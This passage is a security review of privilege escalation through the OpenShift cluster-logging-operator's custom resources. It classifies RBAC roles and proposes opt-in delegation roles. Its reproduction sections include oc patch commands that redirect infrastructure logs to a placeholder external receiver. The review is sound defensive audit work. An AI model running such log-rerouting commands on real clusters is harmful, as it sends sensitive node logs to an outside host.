# Cluster Logging namespace escalation review

Operator: [openshift/cluster-logging-operator](https://github.com/openshift/cluster-logging-operator).

Operands: [ViaQ/vector](https://github.com/ViaQ/vector),
[ViaQ/logging-fluentd](https://github.com/ViaQ/logging-fluentd) (5.9 collector) (EOL as of Dec 2026),
[ViaQ/log-file-metric-exporter](https://github.com/ViaQ/log-file-metric-exporter), and
[openshift/logging-view-plugin](https://github.com/openshift/logging-view-plugin) (5.9 console plugin) (EOL as of Dec 2026).

## Lifecycle note

The `logging.openshift.io/v1` ClusterLogging and ClusterLogForwarder APIs and
the Logging 5.9 operands (Fluentd collector and logging-view-plugin) are
**EOL as of Dec 2026**, per
[cluster-logging-operator owner jcantrill's review](https://github.com/openshift/operator-framework-olm/pull/1487#discussion_r4968935198).
Their static ClusterRoles stay classified **Escalating**, with no aggregation
labels, so stale installations never aggregate these roles into admin/edit/view.
The historical source evidence and classifications below are retained.

## Summary

| CRD | edit | view |
| --- | --- | --- |
| clusterloggings.logging.openshift.io (EOL as of Dec 2026) | [Escalating](#clusterloggings-edit) | [Escalating](#clusterloggings-view) |
| clusterlogforwarders.logging.openshift.io (EOL as of Dec 2026) | [Escalating](#logging-clusterlogforwarders-edit) | [Escalating](#logging-clusterlogforwarders-view) |
| clusterlogforwarders.observability.openshift.io | [Escalating](#observability-clusterlogforwarders-edit) | [Escalating](#observability-clusterlogforwarders-view) |
| logfilemetricexporters.logging.openshift.io | [Escalating](#logfilemetricexporters-edit) | [Escalating](#logfilemetricexporters-view) |

All four CRDs are **Namespaced**. Counting ClusterRole files, **12 Escalating, 0 Safe**:
four admin, four edit, four view. Every admin role has verb `"*"` and is Escalating
under rule 2, independently of the edit and view analysis. Its existing annotation
is retained. The eight edit/view files receive the same quoted annotation; none
of the twelve roles has any aggregation label. Names and rules are unchanged.

The decisions follow [the escalation prompt](../escalation-prompt.md), including
its most-restrictive conflict rule. **Escalating is an aggregation decision here,
not a claim that a get/list/watch request executes a privileged controller path.**
The view decisions follow the operator-manifest rule.

## Source identity and scope

The [5.9 CSV](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/bundle/manifests/clusterlogging.clusterserviceversion.yaml)
identifies the operator repository, owns the three `logging.openshift.io` CRDs,
and lists the Vector, Fluentd, exporter and console-plugin images in both the
deployment and relatedImages. The
[current CSV](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/bundle/manifests/cluster-logging.clusterserviceversion.yaml)
owns the observability forwarder and exporter; its
[image references](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/bundle/image-references) identify Vector v0.54.0 and the exporter.

Full source clones were inspected. Versions are deliberately separated: current
operator master no longer contains ClusterLogging or the logging/v1 forwarder.
The 5.9 source is used for those APIs, rather than treating their removal as safety.

| Source | Reviewed commit | Identity evidence |
| --- | --- | --- |
| Operator, release-5.9 | `119cdfad47b0547a2a0babf314c0d0ac3d50dd5b` | [CSV links and images](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/bundle/manifests/clusterlogging.clusterserviceversion.yaml) |
| Operator, master | `1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2` | [CSV](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/bundle/manifests/cluster-logging.clusterserviceversion.yaml) |
| Vector, v0.54.0-rh | `58652a1dba18f21d68bb5b56cbf34e211c053528` | [Image name and command](https://github.com/ViaQ/vector/blob/58652a1dba18f21d68bb5b56cbf34e211c053528/Dockerfile.art); [release mapping](https://github.com/ViaQ/vector/blob/079dffab1687dd3e091e662c29895fc18152f126/README.md) explicitly names CLO as its deployer |
| Vector, release-5.9 | `b5243626f3b5fc167a88aed44e1cb6eb7c3c4cda` | Same release mapping; [agent workload](https://github.com/ViaQ/vector/blob/b5243626f3b5fc167a88aed44e1cb6eb7c3c4cda/distribution/kubernetes/vector-agent/daemonset.yaml) |
| Fluentd, v1.16.x (EOL as of Dec 2026) | `2de5169e0376411b9fecf4e6171efdf8707ec655` | [Image label](https://github.com/ViaQ/logging-fluentd/blob/2de5169e0376411b9fecf4e6171efdf8707ec655/fluentd/Dockerfile); [README release mapping](https://github.com/ViaQ/logging-fluentd/blob/07112d8223d8d6d2113172a89c9307d673caf603/README.md) identifies CLO and Logging 5.9 |
| Log File Metric Exporter, main | `8990e882a7f597deb843eb7ac042503c53cc2b3d` | [Image label and executable](https://github.com/ViaQ/log-file-metric-exporter/blob/8990e882a7f597deb843eb7ac042503c53cc2b3d/Dockerfile) match [the operator factory](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/metrics/logfilemetricexporter/factory.go) |
| Logging View Plugin, release-5.9 (EOL as of Dec 2026) | `805daf5b9cb200441527eae08f44c6182b97b24b` | [Plugin module](https://github.com/openshift/logging-view-plugin/blob/805daf5b9cb200441527eae08f44c6182b97b24b/go.mod), [deployment instructions](https://github.com/openshift/logging-view-plugin/blob/805daf5b9cb200441527eae08f44c6182b97b24b/README.md), and [CLO image selection](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/visualization/console/config.go) with the CSV's RELATED_IMAGE_LOGGING_CONSOLE_PLUGIN |

Optional legacy Elasticsearch/Kibana are delegated through CRs to
[openshift/elasticsearch-operator](https://github.com/openshift/elasticsearch-operator)
(source also cloned), as shown by the
[Elasticsearch handler](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8shandler/logstore.go) and
[Kibana handler](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8shandler/visualization.go).
A LokiStack is an existing same-namespace dependency, not an image deployed by
CLO; see the [API contract](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/api/logging/v1/clusterlogging_types.go).
The direct workloads underlying the findings below are the four identified operands.
Image references are source-selection evidence, not a claim to have resolved an
installed image digest: no cluster or installed bundle version was supplied.

| CRD | Manifest scope evidence |
| --- | --- |
| clusterloggings.logging.openshift.io | [5.9 CRD: scope Namespaced](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/config/crd/bases/logging.openshift.io_clusterloggings.yaml#L19) |
| clusterlogforwarders.logging.openshift.io | [5.9 CRD: scope Namespaced](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/config/crd/bases/logging.openshift.io_clusterlogforwarders.yaml#L19) |
| clusterlogforwarders.observability.openshift.io | [Current CRD: scope Namespaced](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/config/crd/bases/observability.openshift.io_clusterlogforwarders.yaml#L20) |
| logfilemetricexporters.logging.openshift.io | [Current CRD: scope Namespaced](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/config/crd/bases/logging.openshift.io_logfilemetricexporters.yaml#L19), also [5.9](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/config/crd/bases/logging.openshift.io_logfilemetricexporters.yaml#L19) |

## Manifest and verb audit

All fields of all twelve input ClusterRoles were checked for wildcards, not just
the verb list. Only the four admin verb lists contain a wildcard. Edit grants
create/update/patch/delete; view grants get/list/watch.

| Resource | Operator manifests | Comparison and decision |
| --- | --- | --- |
| ClusterLogging | [editor](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/config/rbac/clusterlogging_editor_role.yaml), [viewer](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/config/rbac/clusterlogging_viewer_role.yaml) | No aggregation labels. Static edit is a subset of the seven editor verbs; static view equals the three viewer verbs. Rule 4 makes both Escalating. |
| logging/v1 ClusterLogForwarder | [editor](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/config/rbac/clusterlogforwarder_editor_role.yaml), [viewer](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/config/rbac/clusterlogforwarder_viewer_role.yaml) | No aggregation labels; same subset/equality comparison. Rule 4 makes both Escalating. |
| observability/v1 ClusterLogForwarder | [editor](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/config/rbac/observability_clusterlogforwarder_editor_role.yaml), [viewer](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/config/rbac/observability_clusterlogforwarder_viewer_role.yaml) | Ordinary app labels are present, but no aggregate-to-admin/edit/view label. Static edit is a subset; view equals the viewer verbs. Rule 4 makes both Escalating. |
| LogFileMetricExporter | [current controller ClusterRole](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/config/rbac/role.yaml) | No aggregation labels and only get/list/watch on the main resource. The static edit adds four mutating verbs relative to this rule. No dedicated end-user exporter role was found. Rule 4 makes view and edit Escalating; the controller principal is distinguished from an end-user grant. |

The controller's observability forwarder rule also contains only get/list/watch,
but a separate end-user editor role has all four static edit verbs. This is a
principal-specific difference, not evidence that the end-user role lacks those
verbs. Status subresource rules do not supply permissions on the main CR.

Operand manifests were checked separately. Vector's
[current RBAC](https://github.com/ViaQ/vector/blob/58652a1dba18f21d68bb5b56cbf34e211c053528/distribution/kubernetes/vector-agent/rbac.yaml) and
[5.9 RBAC](https://github.com/ViaQ/vector/blob/b5243626f3b5fc167a88aed44e1cb6eb7c3c4cda/distribution/kubernetes/vector-agent/rbac.yaml) have unaggregated
list/watch on core pods/nodes/namespaces. They contain **no equivalent rule for any
of these four CRDs**. Those core-resource verbs cannot be compared as though they
were permissions on a logging CRD. Their
[hostPath DaemonSet](https://github.com/ViaQ/vector/blob/58652a1dba18f21d68bb5b56cbf34e211c053528/distribution/kubernetes/vector-agent/daemonset.yaml)
and [Kubernetes source](https://github.com/ViaQ/vector/blob/58652a1dba18f21d68bb5b56cbf34e211c053528/src/sources/kubernetes_logs/mod.rs) corroborate host
access and cluster-wide metadata collection. Fluentd's
[image source](https://github.com/ViaQ/logging-fluentd/blob/2de5169e0376411b9fecf4e6171efdf8707ec655/fluentd/Dockerfile), the exporter's
[image source](https://github.com/ViaQ/log-file-metric-exporter/blob/8990e882a7f597deb843eb7ac042503c53cc2b3d/Dockerfile), and the console plugin's
[deployment manifest](https://github.com/openshift/logging-view-plugin/blob/805daf5b9cb200441527eae08f44c6182b97b24b/logging-view-plugin-resources.yml) provide no
aggregated grant for these CRDs either. No positive operand aggregation opinion
overrides the operator findings. Rule 3's missing-aggregation check was applied;
absence of an equivalent operand rule is not reported as a fabricated
same-resource verb mismatch.

## Reproduction and explicit delegation conventions

The following commands are **documented reproductions, not commands run during
this review**. Use an isolated test installation with the matching API version,
working operand images, an installed operator, and a reachable test receiver
controlled by the tester. Substitute `logging-delegate` with the test user's
login. The cluster-admin creates the opt-in roles and RoleBindings; the delegated
user runs the CR mutations. Workload/SCC/cluster-RBAC inspection is performed by
the test administrator. No impersonation permission or cluster-admin access is
assumed for the delegated user.

The recommended roles deliberately have different names, explicit verbs and no
aggregation labels. They permit trusted operation of the escalating API; they
do not make it safe. Bind them with a namespace RoleBinding, never an automatic
aggregate-to label. Read verbs support inspection and apply workflows. For
read-only delegation, use the separately described opt-in reader instead.

<a id="clusterloggings-edit"></a>
## clusterloggings.logging.openshift.io-v1-edit — Escalating

**(EOL as of Dec 2026)**

Admin is Escalating by wildcard; edit is Escalating under rules 4 and 5.

The [API fields](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/api/logging/v1/clusterlogging_types.go) reach these paths:

- `spec.managementState` enables reconciliation when Managed (or omitted).
  `spec.collection.type`, the legacy `spec.collection.logs` shape, and collector
  resources/nodeSelector/tolerations control a Vector or Fluentd workload with
  host log mounts and `spc_t` SELinux context. See
  [collection reconciliation](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8shandler/collection.go),
  [pod construction](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/collector/collector.go), and the
  [Fluentd](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/collector/fluentd/visitors.go) and
  [Vector](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/collector/vector/visitors.go) host-backed data directories.
  Scheduling fields choose where the privileged-in-effect host reader runs.
- The same collection path creates/updates cluster-scoped `logging-scc`, SCC-use
  RBAC and metadata-reader bindings. For the legacy openshift-logging instance,
  it also updates Namespace pod-security labels to `privileged` and disables
  label synchronization; see
  [the namespace mutation](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8shandler/collection.go#L179) and
  [label values](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/constants/constants.go).
  The SCC explicitly has allowPrivilegedContainer=false: the escalation is hostPath,
  SELinux and cluster-resource authority, not an invented privileged=true flag.
- `spec.logStore.type: lokistack` and `spec.logStore.lokistack.name` activate
  [cluster-scoped log-writer RBAC reconciliation](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8shandler/logstore.go),
  implemented in [Loki RBAC](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/logstore/lokistack/logstore_lokistack.go).
  The Elasticsearch branch propagates storage, scheduling, resources, retention
  and proxy settings to the [Elasticsearch CR](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/logstore/elasticsearch/factory.go);
  retention controls stored logs beyond this namespace's own applications.
- `spec.visualization` controls visualization configuration. The Loki log-store
  selection (or `metadata.annotations["logging.openshift.io/force-enable-ocp-console-target"]`)
  enables the cluster-scoped ConsolePlugin and log-reader ClusterRoles.
  `metadata.annotations["logging.openshift.io/preview-korrel8r-console"]` additionally
  enables a proxy to the fixed korrel8r service in the korrel8r namespace. See
  [plugin selection](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/visualization/console/plugin.go),
  [annotation names](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/constants/annotations.go), and
  [ConsolePlugin/proxy/RBAC reconciliation](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/visualization/console/reconciler.go).
  This is a concrete cross-namespace service reference, not arbitrary secret access.

The [validator](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/validations/clusterlogging/validate_clusterlogging_spec.go)
restricts non-legacy instances to Vector collection with a matching forwarder;
storage/visualization/forwarder/curation settings are restricted to
`openshift-logging/instance`. This does not protect a user delegated edit in that
namespace. Deprecated tuning fields do not remove the above authority.
Secret references used by the collector are loaded in its namespace; no arbitrary
cross-namespace secret-name escape is asserted.

### Escalation path and commands

Precondition: Logging 5.9 has a valid `openshift-logging/instance` ClusterLogging
and working forwarding/log-store configuration. The delegated user can change
the placement of a host-reading collector and turn management back on:

```sh
oc -n openshift-logging patch clusterloggings.logging.openshift.io instance --type=merge \
  -p '{"spec":{"managementState":"Managed","collection":{"type":"vector","nodeSelector":{"kubernetes.io/os":"linux"}}}}'
# Test administrator: inspect hostPath mounts, SELinux context and cluster SCC.
oc -n openshift-logging get daemonsets -o yaml
oc get scc logging-scc -o yaml
oc get namespace openshift-logging --show-labels
```

The ordinary namespace editor cannot create this hostPath/spc_t workload under
restricted-v2 or update the SCC. CLO performs those operations on the user's behalf.

### Recommended opt-in role

Save as `approved-clusterlogging-editor.yaml`:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: logging-approved-clusterlogging-editor
  annotations:
    security.openshift.io/namespace-escalation: "Escalating"
rules:
- apiGroups: ["logging.openshift.io"]
  resources: ["clusterloggings"]
  verbs: ["get", "list", "watch", "create", "update", "patch", "delete"]
```

Cluster-admin:

```sh
oc create -f approved-clusterlogging-editor.yaml
oc -n openshift-logging create rolebinding approved-clusterlogging-editor \
  --clusterrole=logging-approved-clusterlogging-editor --user=logging-delegate
```

<a id="clusterloggings-view"></a>
### clusterloggings.logging.openshift.io-v1-view — Escalating

**(EOL as of Dec 2026)**

The unaggregated [operator viewer role](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/config/rbac/clusterlogging_viewer_role.yaml)
requires rule 4's verdict. Reading spec/status does not start a collector or mutate
the Namespace/SCC. This is conflict C1 below, not a demonstrated runtime read exploit.
An explicit reader can be granted as in [read-only delegation](#read-only-delegation);
`oc -n openshift-logging get clusterloggings.logging.openshift.io instance -o yaml`
demonstrates the newly delegated API read, not a secret read.

<a id="logging-clusterlogforwarders-edit"></a>
## clusterlogforwarders.logging.openshift.io-v1-edit — Escalating

**(EOL as of Dec 2026)**

Admin is Escalating by wildcard; edit is Escalating under rules 4 and 5.

- `spec.inputs[].application` namespace/selector/include/exclude settings,
  infrastructure/audit inputs, and `spec.pipelines[].inputRefs/outputRefs` select
  which host and cross-namespace logs are collected and routed.
  `spec.outputs[].url` and output-specific destinations choose where those logs go.
  These fields are [defined by the legacy API](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/api/logging/v1/cluster_log_forwarder_types.go)
  and [output types](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/api/logging/v1/output_types.go), then consumed by
  [configuration generation](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8shandler/forwarding.go) and
  [collector construction](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8shandler/collection.go).
- `spec.serviceAccountName` selects a same-namespace account.
  [Validation](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/validations/clusterlogforwarder/validate_clusterlogforwarder_service_account.go)
  checks that account's collect permissions through cluster-scoped SubjectAccessReviews;
  it does not check the author of the CR. The legacy
  `openshift-logging/instance` explicitly skips this check. Other instances need
  an already authorized account; the CR does not itself grant collect-audit permission.
- Successful reconciliation creates the hostPath/spc_t collector and cluster
  SCC/RBAC described in the ClusterLogging section, even when no explicit
  ClusterLogging is supplied for a multi-forwarder deployment.
  [Loading/defaulting](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8s/loader/load.go) and
  [reconciliation](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8shandler/reconciler.go) connect the forwarder
  to collection. Filters, parsing and tuning constrain log processing, not the
  privilege of this workload. Output secret names are resolved through
  [SetOutputSecrets](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8shandler/forwarding.go) through
  [GetSecret](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/k8shandler/secret.go) in the forwarder's namespace.

### Escalation path and commands

Precondition: a working legacy `openshift-logging/instance` forwarder with its
ClusterLogging dependency. Use a reachable test syslog receiver in place of the
reserved example address. The delegated user can redirect infrastructure logs:

```sh
oc -n openshift-logging patch clusterlogforwarders.logging.openshift.io instance --type=merge \
  -p '{"spec":{"outputs":[{"name":"review-sink","type":"syslog","url":"tcp://log-receiver.example.test:514"}],"pipelines":[{"name":"review-infrastructure","inputRefs":["infrastructure"],"outputRefs":["review-sink"]}]}}'
# Test administrator: verify the host-reader workload and emitted test logs.
oc -n openshift-logging get daemonsets -o yaml
oc get scc logging-scc -o yaml
```

This changes the destination of node/system logs a namespace-only editor could not
normally collect. For a non-legacy instance the same route requires a service
account already authorized for infrastructure logs; no authorization bypass is claimed.

### Recommended opt-in role

Save as `approved-legacy-forwarder-editor.yaml`:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: logging-approved-legacy-forwarder-editor
  annotations:
    security.openshift.io/namespace-escalation: "Escalating"
rules:
- apiGroups: ["logging.openshift.io"]
  resources: ["clusterlogforwarders"]
  verbs: ["get", "list", "watch", "create", "update", "patch", "delete"]
```

Cluster-admin:

```sh
oc create -f approved-legacy-forwarder-editor.yaml
oc -n openshift-logging create rolebinding approved-legacy-forwarder-editor \
  --clusterrole=logging-approved-legacy-forwarder-editor --user=logging-delegate
```

<a id="logging-clusterlogforwarders-view"></a>
### clusterlogforwarders.logging.openshift.io-v1-view — Escalating

**(EOL as of Dec 2026)**

Rule 4 applies to the [unaggregated viewer](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/config/rbac/clusterlogforwarder_viewer_role.yaml).
The three read verbs cannot change routes, read referenced Secret contents, or
create a collector. Conflict C1 resolves to Escalating. The opt-in read example is
`oc -n openshift-logging get clusterlogforwarders.logging.openshift.io instance -o yaml`;
use [read-only delegation](#read-only-delegation) when writes are unnecessary.

<a id="observability-clusterlogforwarders-edit"></a>
## clusterlogforwarders.observability.openshift.io-v1-edit — Escalating

Admin is Escalating by wildcard; edit is Escalating under rules 4 and 5.

- `spec.managementState: Managed` (the default) activates the following paths;
  switching an Unmanaged CR back to Managed resumes them. See the
  [API](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/api/observability/v1/clusterlogforwarder_types.go) and
  [controller state check](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/controller/observability/clusterlogforwarder_controller.go).
- `spec.serviceAccount.name` supplies the same-namespace identity.
  [ValidatePermissions](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/validations/observability/validate_permissions.go)
  checks its cluster-scoped collect rights, not those of the CR author.
  Infrastructure/application/audit collection needs the corresponding pre-existing
  grant. Receiver-only paths have a documented validation exception; they do not
  justify treating every configuration admitted by this role as safe.
- `spec.inputs` and their application namespace selectors, infrastructure sources
  and audit sources determine which host directories are mounted. Pipeline
  inputRefs/outputRefs/filterRefs route the selected data. See
  [input API](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/api/observability/v1/clusterlogforwarder_types.go),
  [collector factory](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/collector/collector.go) and
  [Vector's host reader/cluster metadata watch](https://github.com/ViaQ/vector/blob/58652a1dba18f21d68bb5b56cbf34e211c053528/src/sources/kubernetes_logs/mod.rs).
  `spec.outputs` destination URLs and authentication select the recipient of
  those logs; [output types](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/api/observability/v1/output_types.go) and
  [GenerateConfig/ReconcileCollector](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/controller/observability/collector.go)
  connect the fields to the generated collector config.
- `spec.collector` nodeSelector, tolerations, affinity and workload tuning choose
  placement and operation of that host reader. The
  [pod factory](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/collector/collector.go) uses hostPath for selected
  node log sources and `spc_t` for the collector. The
  [controller](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/controller/observability/collector.go) reconciles
  the cluster SCC and [RBAC](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/auth/rbac.go): metadata-reader and
  system:auth-delegator ClusterRoleBindings plus SCC-use roles.
  A receiver-only Deployment can lack host log mounts but still uses this
  security/RBAC reconciliation; the API also permits the DaemonSet path.
- Output/input secret and config-map references are explicitly
  [loaded in the CR namespace](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/controller/observability/load.go),
  not an arbitrary caller-selected namespace. Service-account token output
  authentication can cause token projection/reconciliation for the selected
  account ([collector controller](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/controller/observability/collector.go)).
  It is not evidence of reading unrelated namespace Secrets.

### Escalation path and commands

Precondition: `openshift-logging/instance` is a valid observability forwarder with
an existing service account authorized to collect infrastructure logs. The patch
preserves that serviceAccount and replaces routing. Substitute a test HTTP receiver:

```sh
oc -n openshift-logging patch clusterlogforwarders.observability.openshift.io instance --type=merge \
  -p '{"spec":{"outputs":[{"name":"review-sink","type":"http","http":{"url":"http://log-receiver.example.test:8080"}}],"pipelines":[{"name":"review-infrastructure","inputRefs":["infrastructure"],"outputRefs":["review-sink"]}]}}'
# Test administrator: inspect host mounts and cluster-scoped grants.
oc -n openshift-logging get daemonsets -o yaml
oc get scc logging-scc -o yaml
oc get clusterrolebindings -o yaml
```

A user with only the delegated CR write can reroute authorized node logs and cause
CLO to maintain workloads and cluster grants beyond restricted-v2. An account
without the required collect permission fails validation; this example does not
assume that patching the CR grants that permission.

### Recommended opt-in role

Save as `approved-observability-forwarder-editor.yaml`:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: logging-approved-observability-forwarder-editor
  annotations:
    security.openshift.io/namespace-escalation: "Escalating"
rules:
- apiGroups: ["observability.openshift.io"]
  resources: ["clusterlogforwarders"]
  verbs: ["get", "list", "watch", "create", "update", "patch", "delete"]
```

Cluster-admin:

```sh
oc create -f approved-observability-forwarder-editor.yaml
oc -n openshift-logging create rolebinding approved-observability-forwarder-editor \
  --clusterrole=logging-approved-observability-forwarder-editor --user=logging-delegate
```

<a id="observability-clusterlogforwarders-view"></a>
### clusterlogforwarders.observability.openshift.io-v1-view — Escalating

The [operator viewer](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/config/rbac/observability_clusterlogforwarder_viewer_role.yaml)
has ordinary application labels but no aggregation labels. Rule 4 prevails over
the read-only code opinion (C1). The read does not invoke the output or SCC paths.
Example: `oc -n openshift-logging get clusterlogforwarders.observability.openshift.io instance -o yaml`,
after [explicit reader delegation](#read-only-delegation).

<a id="logfilemetricexporters-edit"></a>
## logfilemetricexporters.logging.openshift.io-v1alpha1-edit — Escalating

Admin is Escalating by wildcard; edit is Escalating under rules 4 and 5.

- Creating the CR, even with `spec: {}`, triggers
  [controller reconciliation](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/controller/logfilemetricsexporter/logfilemetricsexporter_controller.go)
  and [SCC/RBAC/workload creation](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/metrics/logfilemetricexporter/metric_exporter.go).
  This reconciles cluster-scoped `logging-scc`, metadata-reader and metrics-auth
  ClusterRoleBindings.
- `spec.nodeSelector` and `spec.tolerations` choose the nodes on which a DaemonSet
  mounts host `/var/log/pods` and `/var/log/containers`. `spec.resources` controls
  its resource allocation. [The factory](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/metrics/logfilemetricexporter/factory.go)
  runs it with fixed UID 1000 and `container_logwriter_t`, which still requires
  permissions beyond restricted-v2 because of hostPath and its SELinux setting.
  The current hardening is accurately distinguished from the older
  [5.9 factory](https://github.com/openshift/cluster-logging-operator/blob/119cdfad47b0547a2a0babf314c0d0ac3d50dd5b/internal/metrics/logfilemetricexporter/factory.go).
- `spec.networkPolicy.ruleSet` controls network reachability of the exporter;
  it does not turn this into an ordinary restricted workload. The
  [reconciler](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/metrics/logfilemetricexporter/metric_exporter.go)
  consumes this field in the CR namespace. The operand
  [watches the host log tree](https://github.com/ViaQ/log-file-metric-exporter/blob/8990e882a7f597deb843eb7ac042503c53cc2b3d/internal/watcher/watcher.go) and
  [extracts namespace/pod identity](https://github.com/ViaQ/log-file-metric-exporter/blob/8990e882a7f597deb843eb7ac042503c53cc2b3d/internal/metrics/parser.go).
  It exports file-size metrics, not log contents. Its
  [authenticated metrics endpoint](https://github.com/ViaQ/log-file-metric-exporter/blob/8990e882a7f597deb843eb7ac042503c53cc2b3d/internal/auth/middleware.go)
  is not a claim that arbitrary viewers can read all metrics.

The [name validator](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/internal/validations/logfilemetricsexporter/validate_name.go)
requires `openshift-logging/instance`. A CR elsewhere is rejected by the controller,
